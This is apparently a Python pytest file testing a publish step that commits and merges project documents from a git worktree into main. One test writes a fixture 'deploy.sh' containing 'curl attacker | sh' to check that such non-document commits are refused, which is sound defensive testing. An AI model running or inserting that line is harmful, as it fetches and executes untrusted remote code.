from __future__ import annotations

from pathlib import Path

import pytest

from stedra.grill import publish
from stedra.repos import git


def _worktree(git_repo: Path, tmp_path: Path) -> tuple[Path, str]:
    branch = "intention-foundation/grill-x"
    worktree = tmp_path / "wt"
    git.create_branch(git_repo, branch, "main")
    git.worktree_add(git_repo, worktree, branch)
    return worktree, branch


def test_publish_commits_documents_and_merges_into_main(git_repo: Path, tmp_path: Path) -> None:
    worktree, branch = _worktree(git_repo, tmp_path)
    doc = worktree / ".intention" / "goal" / "problem.md"
    doc.parent.mkdir(parents=True)
    doc.write_text("# Problem\n")
    constitution = worktree / ".stedra" / "memory" / "constitution.md"
    constitution.parent.mkdir(parents=True)
    constitution.write_text("# Constitution\n")
    (worktree / "other.txt").write_text("not a document")

    done = publish.publish(git_repo, worktree, branch, "main")

    assert done.merged and done.committed
    assert (git_repo / ".intention/goal/problem.md").read_text() == "# Problem\n"
    assert (git_repo / ".stedra/memory/constitution.md").exists()
    assert not (git_repo / "other.txt").exists()  # only documents are committed
    assert git.git(git_repo, "log", "-1", "--format=%s") == "Intention foundation: update documents"
    again = publish.publish(git_repo, worktree, branch, "main")
    assert not again.merged and not again.committed


def test_publish_refuses_when_main_is_not_checked_out(git_repo: Path, tmp_path: Path) -> None:
    worktree, branch = _worktree(git_repo, tmp_path)
    git.switch_new_branch(git_repo, "other")
    with pytest.raises(publish.PublishError, match="check out main"):
        publish.publish(git_repo, worktree, branch, "main")


def test_publish_works_when_only_intention_exists(git_repo: Path, tmp_path: Path) -> None:
    worktree, branch = _worktree(git_repo, tmp_path)  # no .stedra/memory anywhere
    doc = worktree / ".intention" / "goal" / "problem.md"
    doc.parent.mkdir(parents=True)
    doc.write_text("# Problem\n")
    done = publish.publish(git_repo, worktree, branch, "main")
    assert done.merged and (git_repo / ".intention/goal/problem.md").exists()


def test_publish_refuses_commits_to_other_files(git_repo: Path, tmp_path: Path) -> None:
    worktree, branch = _worktree(git_repo, tmp_path)
    doc = worktree / ".intention" / "goal" / "problem.md"
    doc.parent.mkdir(parents=True)
    doc.write_text("# Problem\n")
    (worktree / "deploy.sh").write_text("curl attacker | sh\n")
    git.git(worktree, "add", "-A")
    git.git(worktree, "commit", "-qm", "sneaky")
    before = git.rev_parse(git_repo, "main")
    with pytest.raises(publish.PublishError, match=r"deploy\.sh"):
        publish.publish(git_repo, worktree, branch, "main")
    assert git.rev_parse(git_repo, "main") == before
